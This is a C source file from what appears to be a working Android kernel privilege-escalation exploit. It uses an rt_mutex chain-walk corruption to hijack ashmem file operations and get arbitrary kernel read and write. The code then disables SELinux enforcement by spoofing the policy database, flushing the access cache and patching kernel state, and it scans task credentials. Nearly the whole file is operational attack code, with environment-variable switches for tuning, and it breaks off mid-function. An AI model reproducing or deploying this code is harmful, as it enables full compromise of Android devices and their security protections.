#include "common.h"
#include "hvc_rw.h"
#include "selinux_spoof.h"

/*
 * s22/b0q main route — Quest3(exp64) trigger edition.
 *
 * The futex choreography, stack stamp and sched_setattr trigger all run
 * inside a disposable 32-bit child (src/exp64/, launched via api.c).
 * This replaces the in-process pselect route: there is no pselect
 * return-writeback window, so the consumer can never walk a clobbered
 * waiter (the QEMU TCG panic class is gone by construction).
 */

atomic_int fake_fops_request;
atomic_int fake_fops_done;
int memfd_leak;
/* Set when the stamp/trigger never completed.  Surfaced as exit code 2 so the
 * supervisor stops retrying in this boot: a half-built PI chain is exactly the
 * state where a fresh attempt can panic inside rt_mutex_adjust_prio_chain. */
int stamp_stage_failed;
extern int cfi_restore_failed; /* fops.c */

/* Payload word indices live in exp64/payload.h: the orchestrator fills the
 * buffer at word k, and exp64/stack.c copies word k onto waiter+8*k. */
#include "exp64/payload.h"
#define EXP_BUF_NWORDS EXP_BUFFER_WORDS

/* HVC helpers: hvc_forge_pfx needs the 8-byte page pointer to contain no
 * 0x00 bytes (strscpy stops at NUL).  Read via a shifted safe start and
 * copy only the requested slice. */
static int jer_addr_zero(uintptr_t a) {
  for (int i = 0; i < 8; i++)
    if (((a >> (i * 8)) & 0xff) == 0) return 1;
  return 0;
}

static int jer_hvc_read_any(struct hvc_rw *h, uintptr_t addr, void *out, size_t len) {
  unsigned char tmp[4096];
  size_t done = 0;
  while (done < len) {
    uintptr_t target = addr + done;
    size_t d = 0;
    while (d < 0x400 && jer_addr_zero(target - d)) d++;
    if (d >= 0x400) return -1;
    size_t want = len - done;
    if (want > 0x700) want = 0x700;
    size_t n = d + want;
    if (n > sizeof(tmp)) return -1;
    if (hvc_read_at(h, target - d, tmp, n) != 0) return -1;
    memcpy((unsigned char *)out + done, tmp + d, want);
    done += want;
  }
  return 0;
}

static void jer_find_sid(struct hvc_rw *h) {
  uintptr_t st = kaslr_image_addr(KIMAGE_TEXT_BASE + SELINUX_STATE_OFF);
  uint64_t policy = 0;
  errno = 0;
  int prc = hvc_read_at(h, st + SELINUX_POLICY_OFF, &policy, 8);
  int perr = errno;
  printf("FINDSID raw st=%016lx field=%016lx rc=%d errno=%d val=%016llx\n",
         (unsigned long)st, (unsigned long)(st + SELINUX_POLICY_OFF), prc, perr,
         (unsigned long long)policy);
  if (prc != 0 || (policy >> 48) != 0xffffULL) {
    printf("FINDSID policy read fail\n");
    return;
  }
  printf("FINDSID policy=%016llx\n", (unsigned long long)policy);
  uint64_t sidtab = 0;
  hvc_read_at(h, (uintptr_t)policy, &sidtab, 8);
  uint32_t nprim = 0;
  hvc_read_at(h, (uintptr_t)policy + 0x70, &nprim, 4);
  uint64_t tarr = 0;
  hvc_read_at(h, (uintptr_t)policy + 0xf0, &tarr, 8);
  printf("FINDSID sidtab=%016llx nprim=%u tarr=%016llx\n",
         (unsigned long long)sidtab, nprim, (unsigned long long)tarr);
  if ((sidtab >> 48) != 0xffffULL || (tarr >> 48) != 0xffffULL || nprim < 100 || nprim > 8192) return;
  uint64_t *ptrs = (uint64_t *)malloc((size_t)nprim * 8);
  if (!ptrs) return;
  if (jer_hvc_read_any(h, (uintptr_t)tarr, ptrs, (size_t)nprim * 8) != 0) {
    printf("FINDSID tarr read fail\n");
    free(ptrs);
    return;
  }
  uint32_t want_ids[8];
  const char *want_names[8];
  int nw = 0;
  for (uint32_t i = 0; i < nprim && nw < 8; i++) {
    if ((ptrs[i] >> 48) != 0xffffULL) continue;
    char nm[24];
    memset(nm, 0, sizeof(nm));
    if (jer_hvc_read_any(h, (uintptr_t)ptrs[i], nm, 16) != 0) continue;
    if (strcmp(nm, "installd") == 0 || strcmp(nm, "vold") == 0 || strcmp(nm, "shell") == 0) {
      printf("FINDSID type %s id=%u\n", nm, i + 1);
      want_ids[nw] = i + 1;
      want_names[nw] = nm;
      nw++;
    }
  }
  free(ptrs);
  if (!nw) return;
  {
    unsigned char rb[33];
    memset(rb, 0, sizeof(rb));
    uintptr_t sa = (uintptr_t)sidtab + 1;
    if (jer_addr_zero(sa) || hvc_read_at(h, sa, rb, 32) != 0) {
      printf("FINDSID roots read fail\n");
      return;
    }
    uint64_t r1 = 0, r2 = 0, r3 = 0;
    memcpy(&r1, rb + 7, 8);
    memcpy(&r2, rb + 15, 8);
    memcpy(&r3, rb + 23, 8);
    printf("FINDSID roots1=%016llx roots2=%016llx roots3=%016llx\n",
           (unsigned long long)r1, (unsigned long long)r2, (unsigned long long)r3);
  }
  return;
}


static void build_exp_buffer_fops(uint64_t *buf) {
  memset(buf, 0, EXP_BUF_NWORDS * sizeof(uint64_t));

  /* Write primitive: the chain walk's rt_mutex_dequeue(lock, waiter)
   * (b0q rtmutex.c:663) rb_erases the stamped waiter's tree_entry:
   *   pc=fake_fops (RED, bit0=0 → no rebalance), rb_right=0,
   *   rb_left=target → one-child erase → rb_set_parent(child=target,
   *   parent=fake_fops) writes *target = fake_fops | (*target & 1).
   *   &ashmem_fops is 8-aligned ⇒ *target = fake_fops exactly.
   * Collateral: __rb_change_child stores `target` into fake_fops+0x08
   * (the .llseek slot) — repaired by repair_fake_fops_llseek(). */
  /* JER-TAGPAY: one-shot measurement of the stamp shift.
   * The chain does  ldr x25,[waiter+0x38] ; ldar [x25]  -> faults, and the
   * oops prints x25.  If every payload word carries a unique tag, the value
   * of x25 identifies exactly which word landed at waiter+0x38, which gives
   * the shift  X = 8*index - 0x38  in one run instead of a 30-point sweep. */
  if (getenv("JER_TAGPAY")) {
    for (int _i = 0; _i < 9; _i++)
      buf[_i] = 0x7a00000000000000ULL | (uint64_t)_i;
  }
  buf[EXP_W_TREE_PC] = fake_fops;
  /* JER-WMARK: rb_erase does *(rb_left) = node->__rb_parent_color.
   * rb_left is ashmem_misc.fops, so a unique non-address marker here proves
   * whether the store actually reached that slot.  Read it back with the
   * (now working) configfs read primitive: 0x4a45524d4b41524d.
   * If the slot still holds ashmem_fops, the walk never stored. */
  if (getenv("JER_WMARK"))
    buf[EXP_W_TREE_PC] = 0x4a45524d4b41524dULL;
  /* JER-RIGHTNZ: chain+0x4f8 is  cbz x10,[x8,#8]  -> skips rb_erase when
   * rb_right==0.  With rb_right==0 the walk never reaches rb_erase, so the
   * *(rb_left) = parent_color store never happens - this is why every
   * SLOT write silently no-oped while slide succeeded.  A nonzero, mapped,
   * writable rb_right keeps the walk on the erase path. */
  {
    const char *tr = getenv("JER_TREE_RIGHT");
    const char *tro = getenv("JER_TREE_RIGHT_OFF");
    /* JER-TR-FAKE: point rb_right at our own sprayed page.  chain+0x4f8 is
     *   cbz x10,[x8,#8]  -> skip rb_erase entirely when rb_right==0.
     * fake_lock lives inside the page we control and is mapped, so it is the
     * safest non-zero value: the walk will also deref [rb_right+0x10], which
     * stays inside our page. */
    buf[EXP_W_TREE_RIGHT] = 0;
    if (getenv("JER_TREE_RIGHT_FAKE")) buf[EXP_W_TREE_RIGHT] = fake_lock;
    /* JER-TR-OFF: an image offset is slide-independent and therefore usable
     * before the per-boot base is known. */
    if (tro && *tro)
      buf[EXP_W_TREE_RIGHT] =
          kaslr_image_addr(KIMAGE_TEXT_BASE + strtoull(tro, NULL, 16));
    else if (tr && *tr)
      buf[EXP_W_TREE_RIGHT] = strtoull(tr, NULL, 16);
  }
  buf[EXP_W_TREE_LEFT] = kaslr_image_addr(ASHMEM_MISC_FOPS);
  /* JER-SLOTWRITE: repoint the rb_erase write at random_table[4].data instead
   * of ashmem_misc.fops.  rb_erase does *(rb_left) = parent_color, so with
   *   rb_left       = &random_table[4].data
   *   parent_color  = a valid kernel address T
   * the boot_id proc file starts reading from T.  cat that file is then a
   * kernel-address read that never touches configfs or any fake fops.
   * JER_SLOT_V selects T (hex); default keeps the identity mapping. */
  if (getenv("JER_SLOTWRITE")) {
    buf[EXP_W_TREE_LEFT] = kaslr_image_addr(SLOT_RANDOM_BOOT_ID_DATA);
    /* Offset-based forms: KIMAGE_TEXT_BASE-relative, so the caller does not
     * need the per-boot slide. */
    const char *so = getenv("JER_SLOT_OFF");
    if (so && *so) buf[EXP_W_TREE_LEFT] =
        kaslr_image_addr(KIMAGE_TEXT_BASE + strtoull(so, NULL, 16));
    const char *lf = getenv("JER_SLOT_LEFT");
    if (lf && *lf) buf[EXP_W_TREE_LEFT] = strtoull(lf, NULL, 16);
    /* V priority: JER_SLOT_V (absolute) > JER_VOFF (image offset) > default. */
    uint64_t tv = kaslr_image_addr(SLIDE_SYSCTL_BOOTID_IMAGE);
    const char *v = getenv("JER_SLOT_V");
    const char *vo = getenv("JER_VOFF");
    if (v && *v) tv = strtoull(v, NULL, 16);
    else if (vo && *vo)
      tv = kaslr_image_addr(KIMAGE_TEXT_BASE + strtoull(vo, NULL, 16));
    /* JER_VFAKE: use our own payload page as PAYLOAD.  rb_erase's collateral
     * store is *(PAYLOAD) = VICTIM-8|1, so PAYLOAD must be writable and
     * preferably sacrificial.  The sprayed page is both, and we know its
     * contents, which makes "read it back through tcp_mem" a self-test. */
    if (getenv("JER_VFAKE")) tv = fake_fops;
    /* JER_MMOWNER: use the freshly leaked mm_struct from THIS run as the
     * read target, so the value cannot go stale between runs.
     * data := mm + owner_off, then /proc boot_id prints the owner task. */
    if (getenv("JER_MMOWNER")) {
      extern uintptr_t last_leaked_mm;
      uintptr_t mm = last_leaked_mm;
      if (mm) {
        tv = mm + 0x330;           /* mm_struct.owner */
        buf[EXP_W_TREE_LEFT] = kaslr_image_addr(SLOT_RANDOM_BOOT_ID_DATA);
        pr_warning("JER-MMOWNER mm=%016llx owner_slot=%016llx" "\n",
                   (unsigned long long)mm, (unsigned long long)tv);
      }
    }
    buf[EXP_W_TREE_PC] = tv;
    pr_warning("JER-SLOTWRITE rb_left=%016llx V=%016llx\n",
               (unsigned long long)buf[EXP_W_TREE_LEFT],
               (unsigned long long)buf[EXP_W_TREE_PC]);
  }
  /* JER_PROBE_BADLEFT: poison rb_left with an unmapped userspace address.
   * Chain walk rb_erase()s this node at +0x514 (see chain.txt).  One-child
   * erase does rb_set_parent(child=rb_left, parent) -> writes rb_left+0x8
   * (parent) and rb_left+0 (color).  If rb_left is unmapped the kernel faults
   * at that store, which pstore records: that proves the erase ran.  If the
   * device survives and boot_id is unchanged, the RB_EMPTY_NODE guard at
   * +0x4c4 (cmp node->__rb_parent_color, node) took b.eq and skipped it. */
  {
    const char *bl = getenv("JER_PROBE_BADLEFT");
    if (bl && *bl == '1')
      buf[EXP_W_TREE_LEFT] = 0x0000000000001000ULL;
  }

  buf[EXP_W_PI_TREE_PC] = 0;
  buf[EXP_W_PI_TREE_RIGHT] = 0;
  buf[EXP_W_PI_TREE_LEFT] = 0;

  buf[EXP_W_TASK] = fake_task;
  buf[EXP_W_LOCK] = fake_lock;
  buf[EXP_W_PI_PRIO] = 0; /* overwritten with task->prio by the walk */
  buf[EXP_W_PI_DEADLINE] = 0;

  pr_info("exp64 payload fake_fops=%016llx fake_lock=%016llx write_target=%016llx\n",
          (unsigned long long)fake_fops, (unsigned long long)fake_lock,
          (unsigned long long)kaslr_image_addr(ASHMEM_MISC_FOPS));
}

int doreplacefops(void) {
  if (!page_base || !fake_lock || !fake_fops) {
    cfi_last_step = 30;
    cfi_last_errno = 0;
    pr_error("exp64 route missing kernel page base=%016zx lock=%016zx fops=%016zx\n",
             page_base, fake_lock, fake_fops);
    return 0;
  }

  uint64_t exp_buffer[EXP_BUF_NWORDS];
  build_exp_buffer_fops(exp_buffer);

  int ret = exp_stack_once(exp_buffer);
  if (ret != 0) {
    pr_warning("fops exp_stack_once failed ret=%d errno=%d\n", ret, errno);
    return 0;
  }
  return 1;
}

void reset_main_route_state(void) {
  atomic_store(&cfi_stage_done, 0);
  cfi_last_step = 0;
  cfi_last_errno = 0;
}

static void *cfi_thread(void *arg __attribute__((unused))) {
  while (!atomic_load(&cfi_stage_done) && !atomic_load(&exploit_abort)) {
    atomic_store(&fake_fops_request, 1);
    atomic_store(&fake_fops_done, 0);
    while (!atomic_load(&fake_fops_done) && !atomic_load(&exploit_abort)) {
      usleep(1000);
    }
    if (atomic_load(&exploit_abort)) {
      break;
    }
    pr_info("enter CFI stage\n");
    try_cfi_stage();
  }
  /* release a producer that is still waiting for us */
  atomic_store(&fake_fops_done, 1);
  return NULL;
}

void run_main_route_threads(void) {
  reset_main_route_state();

  /* QEMU/POSIX: prepare_good_kernel_page() forks clone_leak_child(), and that
   * child legitimately calls pthread_create() (KernelSnitch's __increase).
   * A child forked from a multithreaded parent may not do that, so obtain the
   * kernel page HERE, while this process is still single-threaded. */
  if (!getenv("JER_NO_PREPAGE")) {
    page_base = prepare_good_kernel_page(PAGE_PAYLOAD_exp64);
    if (page_base) {
      pr_info("kernel page ready before thread spawn base=%016zx\n", page_base);
    }
  }

  /* JER-NOZRESTORE: honour the documented flag.  Without this the zero
   * restore pass truncates any blob field that contains a 0x00 byte, which
   * is exactly what broke hvc_forge's configfs_buffer.page pointer. */
  {
    extern int g_cfg_skip_restore;
    const char *nz = getenv("JER_NOZRESTORE");
    if (nz && *nz && *nz != '0') g_cfg_skip_restore = 1;
  }

  /* JER-HVCWRITE: configfs_write_once always returns -1/ENOTTY on this
   * build, so try_cfi_stage() bails at step 1 and the FAKEFORK3 root path is
   * never reached.  But hvc_write_at() (hvc_rw.c) only needs a forged
   * ashmem name blob plus pwrite, and it is already used successfully by
   * hvc3_pi_cleanup()/selinux_spoof.c.  So once the kernel page exists, do
   * the whole arbitrary write through hvc instead of configfs write.
   *
   *   JER_HVCWRITE=<hex addr>   address to write
   *   JER_HVCVAL=<hex value>    value to write (8 bytes)
   * Addresses may be image offsets when < 0x100000000. */
  {
    /* Gate to JER_HVCWRITE_EARLY only: the real attempt must run AFTER the
     * fops hijack (see JER-HVCWRITE2 below), otherwise SELinux refuses
     * ashmem_set_name with EACCES. */
    const char *hw = getenv("JER_HVCWRITE_EARLY");
    if (hw && *hw) {
      const char *hv = getenv("JER_HVCVAL");
      if (!page_base) {
        pr_warning("JER-HVCWRITE: no kernel page, cannot proceed\n");
      } else if (!hv || !*hv) {
        pr_warning("JER-HVCWRITE: JER_HVCVAL missing\n");
      } else {
        uintptr_t wa = strtoull(hw, NULL, 16);
        uint64_t wv = strtoull(hv, NULL, 16);
        if (wa < 0x100000000ULL) wa = kaslr_image_addr(KIMAGE_TEXT_BASE + wa);
        int afd = open_ashmem_device();
        if (afd < 0) {
          pr_warning("JER-HVCWRITE: open_ashmem errno=%d\n", errno);
        } else {
          struct hvc_rw h = {.fd = afd, .blk = (uintptr_t)~0ULL};
          uint64_t rd = 0;
          pr_info("JER-HVCWRITE addr=%016lx val=%016llx page=%016zx\n",
                  (unsigned long)wa, (unsigned long long)wv, page_base);
          if (hvc_read_at(&h, wa, &rd, 8) == 0) {
            pr_info("JER-HVCWRITE before=%016llx\n", (unsigned long long)rd);
          } else {
            pr_warning("JER-HVCWRITE read failed errno=%d\n", errno);
          }
          if (hvc_write_at(&h, wa, &wv, 8) == 0) {
            pr_success("JER-HVCWRITE write ok\n");
            if (hvc_read_at(&h, wa, &rd, 8) == 0) {
              pr_success("JER-HVCWRITE after=%016llx\n", (unsigned long long)rd);
            }
          } else {
            pr_warning("JER-HVCWRITE write failed errno=%d\n", errno);
          }
          close(afd);
        }
      }
      fflush(stdout);
      _exit(0);
    }
  }

  pthread_t cfi;
  SYSCHK(pthread_create(&cfi, NULL, cfi_thread, NULL));

  while (!atomic_load(&cfi_stage_done) && !atomic_load(&exploit_abort)) {
    if (atomic_exchange(&fake_fops_request, 0)) {
      if (!page_base) {
        page_base = prepare_good_kernel_page(PAGE_PAYLOAD_exp64);
      }
      reset_main_route_state();
      pr_info("replace_fake_fops this may cause deadlock\n");
      if (!doreplacefops()) {
        /* The stamp/trigger never completed: the fake-fops swap was not
         * installed, so running the CFI stage would only fail (and touch
         * kernel state) with a dead stamp child.  Abort the whole attempt
         * instead of burning a retry on a known-bad chain. */
        pr_warning("stamp/trigger failed; aborting attempt before CFI\n");
        stamp_stage_failed = 1;
        atomic_store(&exploit_abort, 1);
      }
      if (getenv("JER_HVC_HELPER")) atomic_store(&exploit_abort, 1);
      atomic_store(&fake_fops_done, 1);
      if (getenv("JER_SLOT_ONLY")) {
        usleep(200000);
        fflush(stdout);
        _exit(0);
      }
      /* JER_HVC_HELPER: precise kernel read/write via configfs arb-rw,
       * with optional cleanup of the temporary fops hijack. */
      if (getenv("JER_HVC_HELPER")) {
        int hfd = open_ashmem_device();
        if (hfd < 0) {
          pr_warning("HVCH open errno=%d\n", errno);
        } else {
          struct hvc_rw hh = {.fd = hfd, .blk = (uintptr_t)~0ULL};
          uintptr_t st = kaslr_image_addr(KIMAGE_TEXT_BASE + SELINUX_STATE_OFF);
          const char *byp = getenv("JER_HVC_BYPASS");
          if (byp && *byp) {
            uint64_t old = 0, nw = 0, ck = 0;
            if (cfg_read_safe(hfd, st + 8, &old, 8) == 8) {
              pr_info("HVCH prot old=%016llx\n", (unsigned long long)old);
              if (old >= 0xfffffffe87ff0000ULL && old < 0xfffffffe8fff0000ULL) {
                nw = old + 1;
                int wr = (cfg_write_safe(hfd, st + 8, &nw, 8) == 8) ? 0 : -1;
                int rr = (cfg_read_safe(hfd, st + 8, &ck, 8) == 8) ? 0 : -1;
                pr_info("HVCH bypass wr=%d new=%016llx rb=%016llx ok=%d\n",
                        wr, (unsigned long long)nw, (unsigned long long)ck,
                        (wr == 0 && rr == 0 && ck == nw));
              } else {
                pr_warning("HVCH prot out of range\n");
              }
            } else {
              pr_warning("HVCH prot read fail errno=%d\n", errno);
            }
          }
          const char *fp = getenv("JER_FIND_PID");
          if (fp && *fp) {
            uint32_t want = (uint32_t)strtoul(fp, NULL, 0);
            uintptr_t it = kaslr_image_addr(KIMAGE_TEXT_BASE + INIT_TASK_OFF);
            uint64_t head = it + TS_TASKS_OFF, nxt = 0;
            if (hvc_read_at(&hh, head, &nxt, 8) == 0) {
              for (int ti = 0; ti < 8192 && nxt && nxt != head; ti++) {
                uintptr_t t = (uintptr_t)nxt - TS_TASKS_OFF;
                if ((t >> 48) != 0xffffULL) break;
                uint32_t pid = 0; char comm[17]; uint64_t cred = 0, sec = 0;
                uint32_t osid = 0, sid = 0;
                memset(comm, 0, sizeof(comm));
                hvc_read_at(&hh, t + TS_PID_OFF, &pid, 4);
                hvc_read_at(&hh, t + 0x810ULL, comm, 16);
                if (pid == want) {
                  hvc_read_at(&hh, t + TS_CRED_OFF, &cred, 8);
                  if ((cred >> 48) == 0xffffULL) {
                    if (hvc_read_at(&hh, cred + CRED_SECURITY_OFF, &sec, 8) == 0 && (sec >> 48) == 0xffffULL) {
                      hvc_read_at(&hh, sec, &osid, 4);
                      hvc_read_at(&hh, sec + 4, &sid, 4);
                    }
                  }
                  pr_info("HVCH TARGET pid=%u comm=%s task=%016lx cred=%016llx sec=%016llx osid=%u sid=%u\n",
                          pid, comm, (unsigned long)t, (unsigned long long)cred,
                          (unsigned long long)sec, osid, sid);
                  break;
                }
                uint64_t nn = 0;
                if (hvc_read_at(&hh, (uintptr_t)nxt, &nn, 8) != 0) break;
                nxt = nn;
              }
            }
            pr_info("HVCH scan done\n");
          }
          if (getenv("JER_HVC_SCAN_INSTALLD")) {
            struct resolved_sids rs;
            int sr = scan_sidtab(hfd, &rs);
            pr_info("HVCH INSTALLD scan=%d sid=%u shell=%u\n", sr, rs.installd, rs.shell);
          }
          const char *spoof = getenv("JER_HVC_SELINUX_SPOOF");
          if (spoof && *spoof) {
            uint64_t pol = 0;
            if (cfg_read_safe(hfd, st + SELINUX_POLICY_OFF, &pol, 8) == 8) {
              uint64_t fk = 0; int np = 0;
              int ok = fake_policydb_all(hfd, pol, &fk, &np);
              pr_info("HVCH SPOOF ok=%d oldpolicy=%016llx newpolicy=%016llx nprim=%d\n",
                      ok, (unsigned long long)pol, (unsigned long long)fk, np);
            } else {
              pr_warning("HVCH SPOOF policy read fail\n");
            }
          }
          const char *batch = getenv("JER_HVC_BATCH");
          if (batch && *batch) {
            char b[3072];
            strncpy(b, batch, sizeof(b) - 1); b[sizeof(b)-1] = 0;
            char *sv = NULL;
            for (char *tok = strtok_r(b, ",", &sv); tok; tok = strtok_r(NULL, ",", &sv)) {
              char *c = strchr(tok, ':');
              if (!c) { pr_warning("HVCH bad batch token\n"); continue; }
              *c = 0;
              uint64_t a = strtoull(tok, NULL, 16);
              uint64_t v = strtoull(c + 1, NULL, 16);
              if (a < 0x100000000ULL) a = kaslr_image_addr(KIMAGE_TEXT_BASE + a);
              int wr = (cfg_write_safe(hfd, a, &v, 8) == 8) ? 0 : -1;
              uint64_t rb = 0;
              int rr = (cfg_read_safe(hfd, a, &rb, 8) == 8) ? 0 : -1;
              pr_info("HVCH write addr=%016llx val=%016llx wr=%d rb=%016llx rrok=%d ok=%d\n",
                      (unsigned long long)a, (unsigned long long)v, wr,
                      (unsigned long long)rb, rr, (wr == 0 && rr == 0 && rb == v));
            }
          }
          if (getenv("JER_HVC_AVC_FLUSH")) {
            uintptr_t avc_a = kaslr_image_addr(KIMAGE_TEXT_BASE + SELINUX_AVC_OFF);
            static unsigned char zslots[4096]; memset(zslots, 0, sizeof(zslots));
            ssize_t fr = configfs_write_once(hfd, avc_a + AVC_SLOTS_OFF, zslots, sizeof(zslots));
            uint32_t zn = 0;
            cfg_write_safe(hfd, avc_a + AVC_ACTIVE_NODES_OFF, &zn, 4);
            pr_info("HVCH AVCFLUSH wr=%zd want=%zu\n", fr, sizeof(zslots));
          }
          const char *rf = getenv("JER_HVC_RESTORE_FOPS");
          if (rf && *rf) {
            uint64_t orig = kaslr_image_addr(KIMAGE_TEXT_BASE + ASHMEM_FOPS_OFF);
            uint64_t slot = kaslr_image_addr(KIMAGE_TEXT_BASE + ASHMEM_MISC_FOPS_OFF);
            uint64_t rb = 0;
            int wr = (cfg_write_safe(hfd, slot, &orig, 8) == 8) ? 0 : -1;
            int rr = (cfg_read_safe(hfd, slot, &rb, 8) == 8) ? 0 : -1;
            pr_info("HVCH FOPSRESTORE slot=%016llx orig=%016llx wr=%d rb=%016llx rrok=%d ok=%d\n",
                    (unsigned long long)slot, (unsigned long long)orig, wr,
                    (unsigned long long)rb, rr, (wr == 0 && rr == 0 && rb == orig));
          }
          close(hfd);
        }
        fflush(stdout);
        _exit(0);
      }
      /* JER-HVCWRITE (moved here on purpose): ashmem_set_name() is REFUSED by
       * SELinux (EACCES) while /dev/ashmem still has its real fops.  The
       * CFGDIAG lines prove SET_NAME succeeds only AFTER replace_fake_fops
       * installed our table, because then the ioctl runs through fake fops.
       * Running the hvc block before the hijack - as the first version did -
       * therefore always failed with errno=13. */
      {
        const char *hw2 = getenv("JER_HVCWRITE");
        if (hw2 && *hw2) {
          const char *hv2 = getenv("JER_HVCVAL");
          if (page_base && hv2 && *hv2) {
            uintptr_t wa2 = strtoull(hw2, NULL, 16);
            uint64_t wv2 = strtoull(hv2, NULL, 16);
            if (wa2 < 0x100000000ULL) wa2 = kaslr_image_addr(KIMAGE_TEXT_BASE + wa2);
            int afd2 = open_ashmem_device();
            if (afd2 >= 0) {
              struct hvc_rw h2 = {.fd = afd2, .blk = (uintptr_t)~0ULL};
              uint64_t rd2 = 0;
              pr_info("JER-HVCWRITE2 addr=%016lx val=%016llx\n",
                      (unsigned long)wa2, (unsigned long long)wv2);
              if (hvc_read_at(&h2, wa2, &rd2, 8) == 0)
                pr_info("JER-HVCWRITE2 before=%016llx\n", (unsigned long long)rd2);
              else
                pr_warning("JER-HVCWRITE2 read errno=%d\n", errno);
              if (hvc_write_at(&h2, wa2, &wv2, 8) == 0) {
                pr_success("JER-HVCWRITE2 write ok\n");
                if (hvc_read_at(&h2, wa2, &rd2, 8) == 0)
                  pr_success("JER-HVCWRITE2 after=%016llx\n", (unsigned long long)rd2);
              } else {
                pr_warning("JER-HVCWRITE2 write errno=%d\n", errno);
              }
              close(afd2);
            } else {
              pr_warning("JER-HVCWRITE2 open errno=%d\n", errno);
            }
          }
          fflush(stdout);
          _exit(0);
        }
      }
      {
        const char *scan = getenv("JER_HVCSCAN");
        const char *dump = getenv("JER_HVCDUMP");
        if ((scan && *scan && strcmp(scan, "0") != 0) || (dump && *dump)) {
          int afd3 = open_ashmem_device();
          if (afd3 < 0) {
            pr_warning("JER-HVC: open ashmem errno=%d\n", errno);
          } else {
            struct hvc_rw h3 = {.fd = afd3, .blk = (uintptr_t)~0ULL};
            if (dump && *dump) {
              char spec[256];
              strncpy(spec, dump, sizeof(spec) - 1);
              spec[sizeof(spec) - 1] = 0;
              char *colon = strchr(spec, ':');
              if (colon) *colon = 0;
              uintptr_t da = strtoull(spec, NULL, 16);
              size_t dl = colon ? (size_t)strtoull(colon + 1, NULL, 16) : 64;
              if (da < 0x100000000ULL) da = kaslr_image_addr(KIMAGE_TEXT_BASE + da);
              unsigned char buf[1024];
              size_t done = 0;
              while (done < dl) {
                size_t n = dl - done;
                if (n > sizeof(buf)) n = sizeof(buf);
                if (hvc_read_at(&h3, da + done, buf, n) != 0) {
                  pr_warning("JER-HVCDUMP read fail at %016lx errno=%d\n",
                             (unsigned long)(da + done), errno);
                  break;
                }
                {
                  char line[2200];
                  int l = snprintf(line, sizeof(line), "DUMP %016lx ", (unsigned long)(da + done));
                  for (size_t i = 0; i < n && l + 2 < (int)sizeof(line); i++)
                    l += snprintf(line + l, sizeof(line) - l, "%02x", buf[i]);
                  line[l++] = '\n';
                  ssize_t wr = write(1, line, l);
                  (void)wr;
                }
                done += n;
              }
              printf("DUMP-DONE %zu\n", done);
            }
            if (scan && *scan && strcmp(scan, "0") != 0) {
              uintptr_t st = kaslr_image_addr(KIMAGE_TEXT_BASE + SELINUX_STATE_OFF);
              uint64_t pol = 0;
              if (hvc_read_at(&h3, st + SELINUX_POLICY_OFF, &pol, 8) == 0)
                printf("SCAN policy=%016llx\n", (unsigned long long)pol);
              else
                printf("SCAN policy-read-fail errno=%d\n", errno);
              uintptr_t it = kaslr_image_addr(KIMAGE_TEXT_BASE + 0x036d4740ULL);
              uintptr_t head = it + TS_TASKS_OFF;
              uint64_t nxt = 0;
              if (hvc_read_at(&h3, head, &nxt, 8) != 0) printf("SCAN list-read-fail\n");
              for (int ti = 0; ti < 512 && nxt && nxt != head; ti++) {
                uintptr_t t = (uintptr_t)nxt - TS_TASKS_OFF;
                if ((t >> 48) != 0xffff) break;
                uint32_t pid = 0;
                char comm[17];
                uint64_t cred = 0, rcred = 0, sec = 0;
                uint32_t osid = 0, sid = 0;
                memset(comm, 0, sizeof(comm));
                if (hvc_read_at(&h3, t + TS_PID_OFF, &pid, 4) != 0) {
                  printf("SCAN pid-read-fail t=%016lx\n", (unsigned long)t);
                  break;
                }
                hvc_read_at(&h3, t + 0x810ULL, comm, 16);
                hvc_read_at(&h3, t + TS_CRED_OFF, &cred, 8);
                hvc_read_at(&h3, t + TS_REAL_CRED_OFF, &rcred, 8);
                if ((cred >> 48) == 0xffff) {
                  hvc_read_at(&h3, cred + CRED_SECURITY_OFF, &sec, 8);
                  if ((sec >> 48) == 0xffff) {
                    hvc_read_at(&h3, sec, &osid, 4);
                    hvc_read_at(&h3, sec + 4, &sid, 4);
                  }
                }
                printf("TASK %016lx pid=%u comm=%s cred=%016llx sec=%016llx osid=%u sid=%u\n",
                       (unsigned long)t, pid, comm,
                       (unsigned long long)cred, (unsigned long long)sec, osid, sid);
                uint64_t nn = 0;
                if (hvc_read_at(&h3, (uintptr_t)nxt, &nn, 8) != 0) break;
                nxt = nn;
              }
              printf("SCAN-DONE\n");
            }
            close(afd3);
          }
          fflush(stdout);
          _exit(0);
        }
      }
      {
        const char *fs = getenv("JER_FINDSID");
        if (fs && *fs) {
          int afd4 = open_ashmem_device();
          if (afd4 < 0) {
            pr_warning("FINDSID open ashmem errno=%d\n", errno);
          } else {
            struct hvc_rw h4 = {.fd = afd4, .blk = (uintptr_t)~0ULL};
            jer_find_sid(&h4);
            close(afd4);
          }
          printf("FINDSID-DONE\n");
          fflush(stdout);
          _exit(0);
        }
      }
      if (getenv("STOP_AFTER_STAMP")) {
        /* Bisect gate: stop right after the rb-write trigger, before the CFI
         * stage.  Lets us tell "the stamp/trigger leaves the kernel in a bad
         * state" apart from "the CFI/root stage does". */
        pr_warning("STOP_AFTER_STAMP set: stopping after the stamp\n");
        atomic_store(&exploit_abort, 1);
      }
    }
    usleep(10000);
  }

  atomic_store(&fake_fops_done, 1);
  pthread_join(cfi, NULL);
}

static pid_t spawn_allocation_keeper(void) {
  pid_t child = SYSCHK(fork());
  if (child != 0) {
    return child;
  }

  syscall(SYS_prctl, PR_SET_PDEATHSIG, 0, 0, 0, 0);
  syscall(SYS_prctl, PR_SET_NAME, "cve43499-hold", 0, 0, 0);
  syscall(SYS_setsid);

  int null_fd = (int)syscall(SYS_openat, AT_FDCWD, "/dev/null", O_RDWR | O_CLOEXEC, 0);
  if (null_fd >= 0) {
    for (int fd = STDIN_FILENO; fd <= STDERR_FILENO; fd++) {
      if (null_fd != fd) {
        syscall(SYS_dup3, null_fd, fd, 0);
      }
    }
    if (null_fd > STDERR_FILENO) {
      syscall(SYS_close, null_fd);
    }
  } else {
    syscall(SYS_close, STDIN_FILENO);
    syscall(SYS_close, STDOUT_FILENO);
    syscall(SYS_close, STDERR_FILENO);
  }

  struct timespec hold = {
      .tv_sec = 86400,
      .tv_nsec = 0,
  };
  for (;;) {
    syscall(SYS_nanosleep, &hold, NULL);
  }
}

int run_exploit(int argc, char **argv) {
  (void)argc;
  (void)argv;

  disable_rseq_for_thread();
  set_limit();
  if (getenv("VMREADV_TEST")) {
    int pp[2];
    if (pipe(pp) == 0) {
      pid_t c = fork();
      if (c == 0) {
        /* pp[1] = request to parent, pp[0] = ack back. */
        char *m =
